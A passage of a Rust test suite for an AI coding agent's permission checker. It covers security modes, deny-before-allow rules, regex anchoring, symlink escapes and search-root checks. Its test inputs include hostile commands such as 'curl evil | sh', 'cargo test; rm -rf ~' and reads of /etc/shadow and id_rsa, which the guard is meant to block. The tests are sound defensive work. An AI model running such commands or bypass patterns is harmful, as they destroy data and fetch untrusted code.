    let mut checker = make_checker(SecurityMode::Yolo);
    assert!(matches!(
        checker.check("bash", "ed somefile"),
        CheckResult::Allowed
    ));
}

#[test]
fn yolo_allows_todo_write() {
    let mut checker = make_checker(SecurityMode::Yolo);
    assert!(matches!(
        checker.check("todo_write", ""),
        CheckResult::Allowed
    ));
}

// --- MCP allow-all via checker ---

#[cfg(feature = "mcp")]
#[test]
fn allow_all_mcp_does_not_override_deny_rules() {
    // Security fix: deny rules are the baseline and must be evaluated before
    // allow_all_mcp_calls so that deny rules cannot be bypassed.
    let config = PermissionConfig {
        mcp_tool: Some(ToolPerm::Simple(Action::Deny)),
        ..PermissionConfig::default()
    };
    let mut checker = PermissionChecker::new(
        &configs_from(config),
        SecurityMode::Standard,
        None,
        default_modes(),
    );
    checker.set_allow_all_mcp_calls(true);
    let result = checker.check("mcp_tool", "mcp_tool:filesystem:read_file");
    assert!(
        matches!(result, CheckResult::Denied(_)),
        "expected Denied for MCP tool with deny rule even when allow_all_mcp_calls is set, got {:?}",
        result,
    );
}

#[cfg(feature = "mcp")]
#[test]
fn allow_all_mcp_does_not_affect_non_mcp_tools() {
    let config = PermissionConfig {
        bash: Some(ToolPerm::Simple(Action::Deny)),
        ..PermissionConfig::default()
    };
    let mut checker = PermissionChecker::new(
        &configs_from(config),
        SecurityMode::Standard,
        None,
        default_modes(),
    );
    checker.set_allow_all_mcp_calls(true);
    let result = checker.check("bash", "ls");
    assert!(
        matches!(result, CheckResult::Denied(_)),
        "expected Denied for bash even with allow_all_mcp_calls, got {:?}",
        result,
    );
}

// --- todo_write always allowed ---

#[test]
fn todo_write_always_allowed_in_restrictive() {
    let mut checker = make_checker(SecurityMode::Restrictive);
    assert!(matches!(
        checker.check("todo_write", ""),
        CheckResult::Allowed
    ));
}

#[test]
fn todo_write_always_allowed_in_readonly() {
    let mut checker = make_checker(SecurityMode::ReadOnly);
    assert!(matches!(
        checker.check("todo_write", ""),
        CheckResult::Allowed
    ));
}

#[test]
fn todo_write_always_allowed_in_guarded() {
    let mut checker = make_checker(SecurityMode::Guarded);
    assert!(matches!(
        checker.check("todo_write", ""),
        CheckResult::Allowed
    ));
}

#[test]
fn todo_write_always_allowed_in_yolo() {
    let mut checker = make_checker(SecurityMode::Yolo);
    assert!(matches!(
        checker.check("todo_write", ""),
        CheckResult::Allowed
    ));
}

#[test]
fn todo_write_path_check_always_allowed() {
    let mut checker = make_checker(SecurityMode::Restrictive);
    assert!(matches!(
        checker.check_path("todo_write", "/any/path"),
        CheckResult::Allowed
    ));
}

// --- Empty permission_modes (all modes skip config rules) ---

#[test]
fn empty_permission_modes_skips_rules_for_all_modes() {
    let config = PermissionConfig {
        read: Some(ToolPerm::Simple(Action::Allow)),
        ..PermissionConfig::default()
    };
    let mut checker = PermissionChecker::new(
        &configs_from(config),
        SecurityMode::Standard,
        Some(std::path::PathBuf::from("/home/user/project")),
        Some(vec![]), // empty list: no modes apply rules
    );
    // Standard with no rules applied: path tools in CWD still get auto-allow
    assert!(matches!(
        checker.check_path("read", "/home/user/project/src/main.rs"),
        CheckResult::Allowed
    ));
    // Bash has no rules, default action is Allow
    assert!(matches!(
        checker.check("bash", "some_command"),
        CheckResult::Allowed
    ));
}

// --- Standard mode with external_directory rules ---

#[test]
fn standard_external_dir_allow_rule_overrides_default_ask() {
    let config = PermissionConfig {
        external_directory: Some([("/tmp/work/**".to_string(), Action::Allow)].into()),
        ..PermissionConfig::default()
    };
    let configs = configs_from(config);
    let mut checker = PermissionChecker::new(
        &configs,
        SecurityMode::Standard,
        Some(std::path::PathBuf::from("/home/user/project")),
        default_modes(),
    );
    // External path but covered by external_directory allow rule
    let result = checker.check_path("write", "/tmp/work/notes.txt");
    assert!(
        matches!(result, CheckResult::Allowed),
        "expected Allowed for external path covered by allow rule, got {:?}",
        result,
    );
}

#[test]
fn standard_external_dir_deny_rule_overrides_default_ask() {
    let config = PermissionConfig {
        external_directory: Some([("/etc/**".to_string(), Action::Deny)].into()),
        ..PermissionConfig::default()
    };
    let configs = configs_from(config);
    let mut checker = PermissionChecker::new(
        &configs,
        SecurityMode::Standard,
        Some(std::path::PathBuf::from("/home/user/project")),
        default_modes(),
    );
    let result = checker.check_path("write", "/etc/config.conf");
    assert!(
        matches!(result, CheckResult::Denied(_)),
        "expected Denied for external path with deny rule, got {:?}",
        result,
    );
}

// --- ReadOnly with explicit config rules ---

#[test]
fn readonly_respects_explicit_config_allow() {
    let config = PermissionConfig {
        write: Some(ToolPerm::Granular(
            [("**".to_string(), Action::Allow)].into(),
        )),
        ..PermissionConfig::default()
    };
    let mut checker = PermissionChecker::new(
        &configs_from(config),
        SecurityMode::ReadOnly,
        Some(std::path::PathBuf::from("/home/user/project")),
        Some(vec!["readonly".to_string()]),
    );
    // ReadOnly in permission_modes, config rule says write:allow -> Allowed
    assert!(matches!(
        checker.check("write", "/etc/passwd"),
        CheckResult::Allowed
    ));
}

// --- Guarded path operations ---

#[test]
fn guarded_asks_for_external_path_write() {
    let mut checker = make_checker(SecurityMode::Guarded);
    let result = checker.check_path("write", "/etc/config.conf");
    assert!(
        matches!(result, CheckResult::Ask),
        "expected Ask for external write in Guarded, got {:?}",
        result,
    );
}

#[test]
fn guarded_allows_internal_path_read() {
    let mut checker = make_checker(SecurityMode::Guarded);
    assert!(matches!(
        checker.check_path("read", "/home/user/project/src/main.rs"),
        CheckResult::Allowed,
    ));
}

// --- Doom loop across different modes ---

#[test]
fn doom_loop_triggers_in_guarded() {
    let mut checker = make_checker(SecurityMode::Guarded);
    // "echo test" matches echo ** allow rule, so action is Allow.
    // Doom loop should coach instead of asking.
    for _ in 0..4 {
        checker.check("bash", "echo test");
    }
    let result = checker.check("bash", "echo test");
    assert!(
        matches!(result, CheckResult::AllowedWithCoaching(_)),
        "expected AllowedWithCoaching from doom loop in Guarded, got {:?}",
        result,
    );
}

#[test]
fn doom_loop_still_asks_for_read_tool_in_restrictive() {
    let mut checker = make_checker(SecurityMode::Restrictive);
    // In Restrictive, the earlier calls ask (or ask through mode default)
    for _ in 0..4 {
        checker.check("read", "some_file");
    }
    let result = checker.check("read", "some_file");
    assert!(
        matches!(result, CheckResult::Ask),
        "expected Ask from doom loop in Restrictive, got {:?}",
        result,
    );
}

#[test]
fn doom_loop_path_coaches_in_standard_auto_allow() {
    let mut checker = make_checker(SecurityMode::Standard);
    // In Standard, path tools within CWD are auto-allowed.
    // Doom loop should coach instead of asking.
    for _ in 0..4 {
        assert!(matches!(
            checker.check_path("edit", "src/main.rs"),
            CheckResult::Allowed,
        ));
    }
    let result = checker.check_path("edit", "src/main.rs");
    assert!(
        matches!(result, CheckResult::AllowedWithCoaching(_)),
        "expected AllowedWithCoaching for path doom loop in Standard, got {:?}",
        result,
    );
}

// --- Path edge cases ---

#[test]
fn check_path_with_relative_is_not_external_in_standard() {
    let mut checker = make_checker(SecurityMode::Standard);
    assert!(matches!(
        checker.check_path("read", "src/main.rs"),
        CheckResult::Allowed,
    ));
}

#[test]
fn check_path_with_tilde_expansion_internal() {
    // ~ expands to home, which is outside the CWD /home/user/project
    // So this should Ask in Standard mode
    let mut checker = make_checker(SecurityMode::Standard);
    let result = checker.check_path("write", "~/outside.txt");
    assert!(
        matches!(result, CheckResult::Ask),
        "expected Ask for ~ path outside CWD in Standard, got {:?}",
        result,
    );
}

// --- YOLO mode edge cases ---

#[test]
fn yolo_destructive_patterns_are_denied() {
    let mut checker = make_checker(SecurityMode::Yolo);
    // rm -rf /** deny rule now actually denies in YOLO
    assert!(matches!(
        checker.check("bash", "rm -rf /sensitive/data"),
        CheckResult::Denied(_)
    ));
}

#[test]
fn yolo_deny_rules_for_mcp_are_denied() {
    let config = PermissionConfig {
        mcp_tool: Some(ToolPerm::Granular(
            [("mcp_tool:fs:delete_*".to_string(), Action::Deny)].into(),
        )),
        ..PermissionConfig::default()
    };
    let mut checker = PermissionChecker::new(
        &configs_from(config),
        SecurityMode::Yolo,
        None,
        default_modes(),
    );
    // Deny rules now actually deny in YOLO
    assert!(matches!(
        checker.check("mcp_tool", "mcp_tool:fs:delete_file"),
        CheckResult::Denied(_)
    ));
    // Non-destructive MCP still Allowed
    assert!(matches!(
        checker.check("mcp_tool", "mcp_tool:fs:read_file"),
        CheckResult::Allowed
    ));
}

// --- permission=None equivalent (dangerously-skip-permissions) ---
// Test that when permission is None, check_perm returns Ok(None)
// This is tested via check_perm in tools/mod.rs, but we verify the checker
// itself would be bypassed by testing with PermissionChecker not created.

#[tokio::test]
async fn check_perm_skipped_when_permission_is_none() {
    // When permission is None, tools/mod.rs check_perm returns Ok(None) immediately.
    // This test verifies the logic path: None means no checks run.
    let perm: Option<std::sync::Arc<std::sync::Mutex<PermissionChecker>>> = None;
    let ask_tx: Option<crate::permission::ask::AskSender> = None;
    let result = crate::agent::tools::check_perm(&perm, &ask_tx, "bash", "rm -rf /").await;
    assert!(result.is_ok(), "expected Ok when permission is None");
    assert!(
        result.unwrap().is_none(),
        "expected None coaching when permission is None"
    );
}

#[tokio::test]
async fn check_perm_path_skipped_when_permission_is_none() {
    let perm: Option<std::sync::Arc<std::sync::Mutex<PermissionChecker>>> = None;
    let ask_tx: Option<crate::permission::ask::AskSender> = None;
    let result = crate::agent::tools::check_perm_path(&perm, &ask_tx, "write", "/etc/passwd").await;
    assert!(result.is_ok(), "expected Ok when permission is None");
    assert!(
        result.unwrap().is_none(),
        "expected None coaching when permission is None"
    );
}

// --- MCP deny in Guarded mode ---

#[test]
fn guarded_mcp_tool_asks_when_no_rule() {
    let mut checker = make_checker(SecurityMode::Guarded);
    // MCP tool is not a read tool -> Ask
    assert!(matches!(
        checker.check("mcp_tool", "mcp_tool:fs:write_file"),
        CheckResult::Ask,
    ));
}

// --- Read-equivalent MCP tools allowed in ReadOnly / PlanWrite ---

#[test]
fn readonly_allows_exa_mcp_tools() {
    let mut checker = make_checker(SecurityMode::ReadOnly);
    assert!(matches!(
        checker.check("mcp_tool", "mcp_tool:Exa Web Search:websearch"),
        CheckResult::Allowed,
    ));
    assert!(matches!(
        checker.check("mcp_tool", "mcp_tool:Exa Web Search:webfetch"),
        CheckResult::Allowed,
    ));
}

#[test]
fn planwrite_allows_exa_mcp_tools() {
    let mut checker = make_checker(SecurityMode::PlanWrite);
    assert!(matches!(
        checker.check("mcp_tool", "mcp_tool:Exa Web Search:websearch"),
        CheckResult::Allowed,
    ));
    assert!(matches!(
        checker.check("mcp_tool", "mcp_tool:Exa Web Search:webfetch"),
        CheckResult::Allowed,
    ));
}

#[test]
fn readonly_allows_context7_mcp_tools() {
    let mut checker = make_checker(SecurityMode::ReadOnly);
    assert!(matches!(
        checker.check("mcp_tool", "mcp_tool:Context7:get_context"),
        CheckResult::Allowed,
    ));
    assert!(matches!(
        checker.check("mcp_tool", "mcp_tool:Context7:search_docs"),
        CheckResult::Allowed,
    ));
}

#[test]
fn planwrite_allows_context7_mcp_tools() {
    let mut checker = make_checker(SecurityMode::PlanWrite);
    assert!(matches!(
        checker.check("mcp_tool", "mcp_tool:Context7:get_context"),
        CheckResult::Allowed,
    ));
    assert!(matches!(
        checker.check("mcp_tool", "mcp_tool:Context7:search_docs"),
        CheckResult::Allowed,
    ));
}

#[test]
fn readonly_allows_grepapp_mcp_tools() {
    let mut checker = make_checker(SecurityMode::ReadOnly);
    assert!(matches!(
        checker.check("mcp_tool", "mcp_tool:Grep.app:search_code"),
        CheckResult::Allowed,
    ));
    assert!(matches!(
        checker.check("mcp_tool", "mcp_tool:Grep.app:search_repos"),
        CheckResult::Allowed,
    ));
}

#[test]
fn planwrite_allows_grepapp_mcp_tools() {
    let mut checker = make_checker(SecurityMode::PlanWrite);
    assert!(matches!(
        checker.check("mcp_tool", "mcp_tool:Grep.app:search_code"),
        CheckResult::Allowed,
    ));
    assert!(matches!(
        checker.check("mcp_tool", "mcp_tool:Grep.app:search_repos"),
        CheckResult::Allowed,
    ));
}

#[test]
fn readonly_case_insensitive_mcp_prefix_match() {
    let mut checker = make_checker(SecurityMode::ReadOnly);
    assert!(matches!(
        checker.check("mcp_tool", "mcp_tool:exa web search:websearch"),
        CheckResult::Allowed,
    ));
    assert!(matches!(
        checker.check("mcp_tool", "mcp_tool:CONTEXT7:some_tool"),
        CheckResult::Allowed,
    ));
}

#[test]
fn readonly_denies_non_read_equivalent_mcp_tools() {
    let mut checker = make_checker(SecurityMode::ReadOnly);
    assert!(matches!(
        checker.check("mcp_tool", "mcp_tool:filesystem:write_file"),
        CheckResult::Denied(_),
    ));
    assert!(matches!(
        checker.check("mcp_tool", "mcp_tool:other_server:some_tool"),
        CheckResult::Denied(_),
    ));
}

#[test]
fn readonly_denies_unrelated_prefix() {
    let mut checker = make_checker(SecurityMode::ReadOnly);
    // Similar-looking prefixes that don"t match read-equivalent servers
    assert!(matches!(
        checker.check("mcp_tool", "mcp_tool:exa:websearch"),
        CheckResult::Denied(_),
    ));
    assert!(matches!(
        checker.check("mcp_tool", "mcp_tool:context7extra:some_tool"),
        CheckResult::Denied(_),
    ));
}

#[test]
fn standard_mode_still_allows_exa_mcp_via_default() {
    let mut checker = make_checker(SecurityMode::Standard);
    assert!(matches!(
        checker.check("mcp_tool", "mcp_tool:Exa Web Search:websearch"),
        CheckResult::Allowed,
    ));
}

// --- Standard mode respects config allow for specific paths ---

#[test]
fn standard_respects_config_allow_over_cwd_auto_allow() {
    // CWD auto-allow already returns Allow, but we test that an explicit
    // Allow rule for an external path overrides the Ask default
    let config = PermissionConfig {
        bash: Some(ToolPerm::Granular(
            [("pip install **".to_string(), Action::Allow)].into(),
        )),
        ..PermissionConfig::default()
    };
    let mut checker = PermissionChecker::new(
        &configs_from(config),
        SecurityMode::Standard,
        Some(std::path::PathBuf::from("/home/user/project")),
        default_modes(),
    );
    assert!(matches!(
        checker.check("bash", "pip install requests"),
        CheckResult::Allowed,
    ));
}

// --- check_perm non-interactive Ask denial (guards headless dispatch) ---

#[tokio::test]
async fn check_perm_denies_non_interactively_when_ask_tx_is_none_and_verdict_is_ask() {
    // Guarded mode with no matching rule asks for non-read tools (see
    // guarded_asks_for_write_and_bash above), so this checker's verdict for
    // "write" is CheckResult::Ask.
    let checker = make_checker(SecurityMode::Guarded);
    let perm: Option<crate::permission::checker::PermCheck> =
        Some(std::sync::Arc::new(std::sync::Mutex::new(checker)));
    let ask_tx: Option<crate::permission::ask::AskSender> = None;

    let result = crate::agent::tools::check_perm(&perm, &ask_tx, "write", "/etc/passwd").await;

    match result {
        Err(crate::agent::tools::ToolError::Msg(msg)) => {
            assert_eq!(msg, crate::agent::tools::NO_ASK_CHANNEL_DENIAL);
            assert!(msg.starts_with("Permission denied (non-interactive mode)"));
        }
        other => panic!("expected non-interactive Ask denial error, got {:?}", other),
    }
}

// --- S2: simple rules, invalid regex fallback, allow-regex anchoring ---

fn regex_configs(config: PermissionConfig) -> PermissionConfigs {
    PermissionConfigs {
        regex: config,
        ..PermissionConfigs::default()
    }
}

#[test]
fn simple_deny_matches_inputs_containing_slashes() {
    let config = PermissionConfig {
        bash: Some(ToolPerm::Simple(Action::Deny)),
        write: Some(ToolPerm::Simple(Action::Deny)),
        ..PermissionConfig::default()
    };
    let mut checker = PermissionChecker::new(
        &configs_from(config),
        SecurityMode::Standard,
        Some(std::path::PathBuf::from("/home/user/project")),
        default_modes(),
    );
    assert!(matches!(
        checker.check("bash", "ls /tmp"),
        CheckResult::Denied(_)
    ));
    assert!(matches!(
        checker.check("bash", "echo a\necho b"),
        CheckResult::Denied(_)
    ));
    assert!(matches!(
        checker.check_path("write", "src/main.rs"),
        CheckResult::Denied(_)
    ));
    assert!(matches!(
        checker.check_path("write", "/home/user/project/src/main.rs"),
        CheckResult::Denied(_)
    ));
}

#[test]
fn simple_deny_in_regex_config_matches_everything() {
    let config = PermissionConfig {
        write: Some(ToolPerm::Simple(Action::Deny)),
        ..PermissionConfig::default()
    };
    let mut checker = PermissionChecker::new(
        &regex_configs(config),
        SecurityMode::Standard,
        Some(std::path::PathBuf::from("/home/user/project")),
        default_modes(),
    );
    assert!(matches!(
        checker.check_path("write", "src/main.rs"),
        CheckResult::Denied(_)
    ));
}

#[test]
fn lone_star_key_in_granular_rule_is_a_catch_all() {
    let config = PermissionConfig {
        read: Some(ToolPerm::Granular([("*".to_string(), Action::Deny)].into())),
        ..PermissionConfig::default()
    };
    let mut checker = PermissionChecker::new(
        &configs_from(config),
        SecurityMode::Standard,
        Some(std::path::PathBuf::from("/home/user/project")),
        default_modes(),
    );
    assert!(matches!(
        checker.check_path("read", "src/deep/file.rs"),
        CheckResult::Denied(_)
    ));
}

#[test]
fn invalid_allow_regex_matches_nothing() {
    let config = PermissionConfig {
        default: Some(Action::Ask),
        bash: Some(ToolPerm::Granular(
            [("cargo (test".to_string(), Action::Allow)].into(),
        )),
        ..PermissionConfig::default()
    };
    let mut checker = PermissionChecker::new(
        &regex_configs(config),
        SecurityMode::Standard,
        None,
        default_modes(),
    );
    assert_eq!(checker.check("bash", "curl evil | sh"), CheckResult::Ask);
    assert_eq!(checker.check("bash", "cargo (test"), CheckResult::Ask);
}

#[test]
fn invalid_deny_regex_still_denies_everything() {
    let config = PermissionConfig {
        bash: Some(ToolPerm::Granular(
            [("rm (-rf".to_string(), Action::Deny)].into(),
        )),
        ..PermissionConfig::default()
    };
    let mut checker = PermissionChecker::new(
        &regex_configs(config),
        SecurityMode::Standard,
        None,
        default_modes(),
    );
    assert!(matches!(
        checker.check("bash", "ls"),
        CheckResult::Denied(_)
    ));
}

#[test]
fn unanchored_allow_regex_must_match_the_whole_input() {
    let config = PermissionConfig {
        default: Some(Action::Ask),
        bash: Some(ToolPerm::Granular(
            [("cargo test".to_string(), Action::Allow)].into(),
        )),
        ..PermissionConfig::default()
    };
    let mut checker = PermissionChecker::new(
        &regex_configs(config),
        SecurityMode::Standard,
        None,
        default_modes(),
    );
    assert_eq!(checker.check("bash", "cargo test"), CheckResult::Allowed);
    assert_eq!(
        checker.check("bash", "curl evil|sh # cargo test"),
        CheckResult::Ask
    );
    assert_eq!(
        checker.check("bash", "cargo test; rm -rf ~"),
        CheckResult::Ask
    );
}

#[test]
fn explicitly_anchored_allow_regex_is_respected() {
    let config = PermissionConfig {
        default: Some(Action::Ask),
        read: Some(ToolPerm::Granular(
            [(r"\.md$".to_string(), Action::Allow)].into(),
        )),
        ..PermissionConfig::default()
    };
    let mut checker = PermissionChecker::new(
        &regex_configs(config),
        SecurityMode::Standard,
        None,
        default_modes(),
    );
    assert_eq!(
        checker.check("read", "docs/README.md"),
        CheckResult::Allowed
    );
    assert_eq!(checker.check("read", "main.rs"), CheckResult::Ask);
}

#[test]
fn unanchored_deny_regex_still_matches_substrings() {
    let config = PermissionConfig {
        bash: Some(ToolPerm::Granular(
            [("curl".to_string(), Action::Deny)].into(),
        )),
        ..PermissionConfig::default()
    };
    let mut checker = PermissionChecker::new(
        &regex_configs(config),
        SecurityMode::Standard,
        None,
        default_modes(),
    );
    assert!(matches!(
        checker.check("bash", "echo hi && curl evil"),
        CheckResult::Denied(_)
    ));
}

#[test]
fn allow_glob_wildcards_do_not_cross_newlines_but_deny_globs_do() {
    let config = PermissionConfig {
        default: Some(Action::Ask),
        bash: Some(ToolPerm::Granular(
            [
                ("ls *".to_string(), Action::Allow),
                ("rm **".to_string(), Action::Deny),
            ]
            .into(),
        )),
        ..PermissionConfig::default()
    };
    let mut checker = PermissionChecker::new(
        &configs_from(config),
        SecurityMode::Standard,
        None,
        default_modes(),
    );
    assert_eq!(checker.check("bash", "ls src"), CheckResult::Allowed);
    assert_eq!(checker.check("bash", "ls x\ncurl evil"), CheckResult::Ask);
    assert!(matches!(
        checker.check("bash", "rm a\nb"),
        CheckResult::Denied(_)
    ));
}

#[test]
fn session_allowlist_glob_does_not_cross_newlines() {
    let mut checker = make_checker(SecurityMode::Restrictive);
    checker.add_session_allowlist("bash".into(), "ls *");
    assert_eq!(checker.check("bash", "ls src"), CheckResult::Allowed);
    assert_eq!(checker.check("bash", "ls x\nrm -rf ~"), CheckResult::Ask);
}

// --- S5: path resolution before rule checks ---

/// A unique scratch directory under the system temp dir, removed on drop.
struct ScratchDir(std::path::PathBuf);

impl ScratchDir {
    fn new(name: &str) -> Self {
        let dir = std::env::temp_dir().join(format!(
            "zerostack-permpath-{name}-{}-{}",
            std::process::id(),
            std::time::SystemTime::now()
                .duration_since(std::time::UNIX_EPOCH)
                .unwrap()
                .as_nanos()
        ));
        std::fs::create_dir_all(&dir).unwrap();
        ScratchDir(dir.canonicalize().unwrap())
    }

    fn path(&self) -> &std::path::Path {
        &self.0
    }

    fn str(&self) -> String {
        self.0.to_string_lossy().to_string()
    }
}

impl Drop for ScratchDir {
    fn drop(&mut self) {
        let _ = std::fs::remove_dir_all(&self.0);
    }
}

fn checker_in(
    dir: &std::path::Path,
    config: PermissionConfig,
    mode: SecurityMode,
) -> PermissionChecker {
    PermissionChecker::new(
        &configs_from(config),
        mode,
        Some(dir.to_path_buf()),
        default_modes(),
    )
}

fn deny_read_under(dir: &str) -> PermissionConfig {
    PermissionConfig {
        read: Some(ToolPerm::Granular(
            [(format!("{dir}/**"), Action::Deny)].into(),
        )),
        ..PermissionConfig::default()
    }
}

#[test]
fn resolve_for_policy_normalises_and_reappends_missing_tail() {
    use crate::permission::checker::resolve_for_policy;
    let p = resolve_for_policy("a/./b/../c/new.txt", "/nonexistent-zs-root/proj");
    assert_eq!(
        p.lexical,
        std::path::PathBuf::from("/nonexistent-zs-root/proj/a/c/new.txt")
    );
    assert_eq!(p.resolved, p.lexical);
}

#[cfg(unix)]
#[test]
fn resolve_for_policy_follows_symlinks_including_dangling_ones() {
    use crate::permission::checker::resolve_for_policy;
    let proj = ScratchDir::new("resolve-proj");
    let outside = ScratchDir::new("resolve-out");
    std::os::unix::fs::symlink(outside.path(), proj.path().join("r")).unwrap();
    std::os::unix::fs::symlink(
        outside.path().join("missing/file.txt"),
        proj.path().join("dangling"),
    )
    .unwrap();

    let p = resolve_for_policy("r/sub/x.txt", &proj.str());
    assert_eq!(p.lexical, proj.path().join("r/sub/x.txt"));
    assert_eq!(p.resolved, outside.path().join("sub/x.txt"));

    let p = resolve_for_policy("dangling", &proj.str());
    assert_eq!(p.resolved, outside.path().join("missing/file.txt"));

    // `..` after a symlink applies to the link target, as the OS does.
    let p = resolve_for_policy("r/../x", &proj.str());
    assert_eq!(p.lexical, proj.path().join("x"));
    assert_eq!(p.resolved, outside.path().parent().unwrap().join("x"));
}

#[test]
fn deny_rule_matches_after_dotdot_normalisation() {
    let config = PermissionConfig {
        read: Some(ToolPerm::Granular(
            [("/etc/**".to_string(), Action::Deny)].into(),
        )),
        ..PermissionConfig::default()
    };
    let mut checker = PermissionChecker::new(
        &configs_from(config),
        SecurityMode::Yolo,
        Some(std::path::PathBuf::from("/home/user/project")),
        default_modes(),
    );
    assert!(matches!(
        checker.check_path("read", "/tmp/../etc/shadow"),
        CheckResult::Denied(_)
    ));
    assert!(matches!(
        checker.check_path("read", "../../../etc/shadow"),
        CheckResult::Denied(_)
    ));
}

#[cfg(unix)]
#[test]
fn deny_rule_matches_symlink_target() {
    let proj = ScratchDir::new("deny-proj");
    let secret = ScratchDir::new("deny-secret");
    std::fs::write(secret.path().join("key"), "s3cr3t").unwrap();
    std::os::unix::fs::symlink(secret.path().join("key"), proj.path().join("link")).unwrap();

    let mut checker = checker_in(
        proj.path(),
        deny_read_under(&secret.str()),
        SecurityMode::Yolo,
    );
    assert!(matches!(
        checker.check_path("read", "link"),
        CheckResult::Denied(_)
    ));
}

#[cfg(unix)]
#[test]
fn symlinked_directory_to_outside_is_external_even_for_new_files() {
    let proj = ScratchDir::new("ext-proj");
    std::os::unix::fs::symlink("/", proj.path().join("r")).unwrap();
    let mut checker = checker_in(
        proj.path(),
        PermissionConfig::default(),
        SecurityMode::Standard,
    );
    assert_eq!(
        checker.check_path("write", "r/zerostack-does-not-exist/x"),
        CheckResult::Ask
    );
    // A genuinely internal new file is still auto-allowed.
    assert_eq!(
        checker.check_path("write", "new_dir/new_file.rs"),
        CheckResult::Allowed
    );
}

#[cfg(unix)]
#[test]
fn dangling_symlink_to_outside_is_external() {
    let proj = ScratchDir::new("dangle-proj");
    // A dangling target outside the project and outside the temp directory:
    // writes there are not scratch output, so they ask.
    std::os::unix::fs::symlink(
        "/home/user/dangle-out/not-yet.txt",
        proj.path().join("innocent.txt"),
    )
    .unwrap();
    let mut checker = checker_in(
        proj.path(),
        PermissionConfig::default(),
        SecurityMode::Standard,
    );
    assert_eq!(
        checker.check_path("write", "innocent.txt"),
        CheckResult::Ask
    );
}

#[cfg(unix)]
#[test]
fn allow_rule_does_not_follow_symlink_out_of_allowed_tree() {
    let proj = ScratchDir::new("allow-proj");
    let outside = ScratchDir::new("allow-out");
    std::fs::create_dir_all(proj.path().join("src")).unwrap();
    std::os::unix::fs::symlink(outside.path(), proj.path().join("src/escape")).unwrap();
    let config = PermissionConfig {
        write: Some(ToolPerm::Granular(
            [("src/**".to_string(), Action::Allow)].into(),
        )),
        ..PermissionConfig::default()
    };
    let mut checker = checker_in(proj.path(), config, SecurityMode::Guarded);
    assert_eq!(
        checker.check_path("write", "src/main.rs"),
        CheckResult::Allowed
    );
    assert_eq!(
        checker.check_path("write", "src/escape/payload"),
        CheckResult::Ask
    );
}

#[cfg(unix)]
#[test]
fn planwrite_refuses_plan_file_symlinked_outside() {
    let proj = ScratchDir::new("plan-proj");
    let outside = "/home/user/plan-out";
    std::os::unix::fs::symlink(format!("{outside}/.bashrc"), proj.path().join("PLAN.md")).unwrap();
    let mut checker = checker_in(
        proj.path(),
        PermissionConfig::default(),
        SecurityMode::PlanWrite,
    );
    assert!(matches!(
        checker.check_path("write", "PLAN.md"),
        CheckResult::Denied(_)
    ));
    assert_eq!(
        checker.check_path("write", "PLAN-next.md"),
        CheckResult::Allowed
    );
    // A PLAN file outside the project is not a plan file either.
    assert!(matches!(
        checker.check_path("write", &format!("{outside}/PLAN.md")),
        CheckResult::Denied(_)
    ));
}

// --- S3: grep / find_files search roots ---

#[test]
fn search_root_applies_read_deny_rules_and_external_ask() {
    let config = PermissionConfig {
        read: Some(ToolPerm::Granular(
            [("/home/user/project/secrets/**".to_string(), Action::Deny)].into(),
        )),
        ..PermissionConfig::default()
    };
    let mut checker = PermissionChecker::new(
        &configs_from(config),
        SecurityMode::Standard,
        Some(std::path::PathBuf::from("/home/user/project")),
        default_modes(),
    );
    assert!(matches!(
        checker.check_search_root("secrets/keys"),
        CheckResult::Denied(_)
    ));
    assert_eq!(checker.check_search_root("/etc"), CheckResult::Ask);
    assert_eq!(checker.check_search_root("."), CheckResult::Allowed);
    assert_eq!(checker.check_search_root("src"), CheckResult::Allowed);
}

#[test]
fn search_root_check_does_not_break_doom_loop_tracking() {
    let mut checker = make_checker(SecurityMode::Standard);
    for _ in 0..4 {
        assert_eq!(checker.check("grep", "foo"), CheckResult::Allowed);
        assert_eq!(checker.check_search_root("."), CheckResult::Allowed);
    }
    assert!(matches!(
        checker.check("grep", "foo"),
        CheckResult::AllowedWithCoaching(_)
    ));
}

fn shared(checker: PermissionChecker) -> Option<crate::permission::checker::PermCheck> {
    Some(std::sync::Arc::new(std::sync::Mutex::new(checker)))
}

#[tokio::test]
async fn grep_tool_checks_its_search_path() {
    use rig::tool::Tool;
    let proj = ScratchDir::new("grep-proj");
    let secret = ScratchDir::new("grep-secret");
    std::fs::write(secret.path().join("key"), "TOKEN=abc").unwrap();
    let perm = shared(checker_in(
        proj.path(),
        deny_read_under(&secret.str()),
        SecurityMode::Yolo,
    ));
    let tool = crate::agent::tools::GrepTool::new(perm, None, 100);
    let mut ctx = rig::tool::ToolContext::new();
    let result = tool
        .call(
            &mut ctx,
            crate::agent::tools::GrepArgs {
                pattern: "TOKEN".into(),
                path: Some(secret.str()),
                include: None,
                context_lines: None,
            },
        )
        .await;
    match result {
        Err(crate::agent::tools::ToolError::Msg(m)) => assert!(m.contains("Permission denied")),
        Ok(out) => panic!("grep must not search a denied path, got {out}"),
    }
}

#[tokio::test]
async fn find_files_tool_checks_its_search_path() {
    use rig::tool::Tool;
    let proj = ScratchDir::new("ff-proj");
    let outside = ScratchDir::new("ff-out");
    std::fs::write(outside.path().join("id_rsa"), "x").unwrap();
    // Standard mode, no ask channel: an outside-the-project root is Ask,
    // which becomes a denial without an ask channel.
    let perm = shared(checker_in(
        proj.path(),
        PermissionConfig::default(),
        SecurityMode::Standard,
    ));
    let tool = crate::agent::tools::FindFilesTool::new(perm.clone(), None, 100);
    let mut ctx = rig::tool::ToolContext::new();
    let result = tool
        .call(
            &mut ctx,
            crate::agent::tools::FindFilesArgs {
                pattern: ".*".into(),
                path: Some(outside.str()),
            },
        )
        .await;
    match result {
        Err(crate::agent::tools::ToolError::Msg(m)) => {
            assert!(
                m.starts_with("Permission denied (non-interactive mode)"),
                "{m}"
            )
        }
        Ok(out) => panic!("find_files must not list an external path, got {out}"),
    }

    // Deny rules apply too, even in yolo mode.
    let perm = shared(checker_in(
        proj.path(),
        deny_read_under(&outside.str()),
        SecurityMode::Yolo,
    ));
    let tool = crate::agent::tools::FindFilesTool::new(perm, None, 100);
    let result = tool
        .call(
            &mut ctx,
            crate::agent::tools::FindFilesArgs {
                pattern: ".*".into(),
                path: Some(outside.str()),
            },
        )
        .await;
    assert!(result.is_err());
}

#[tokio::test]
async fn find_files_expands_tilde_in_search_path() {
    use rig::tool::Tool;
    let Some(home) = dirs::home_dir() else {
        return;
    };
    // Deny everything under $HOME for read; `~` must be expanded for the
    // check (and the walk) rather than treated as a literal directory.
    let config = deny_read_under(&home.to_string_lossy());
    let perm = shared(PermissionChecker::new(
        &configs_from(config),
        SecurityMode::Yolo,
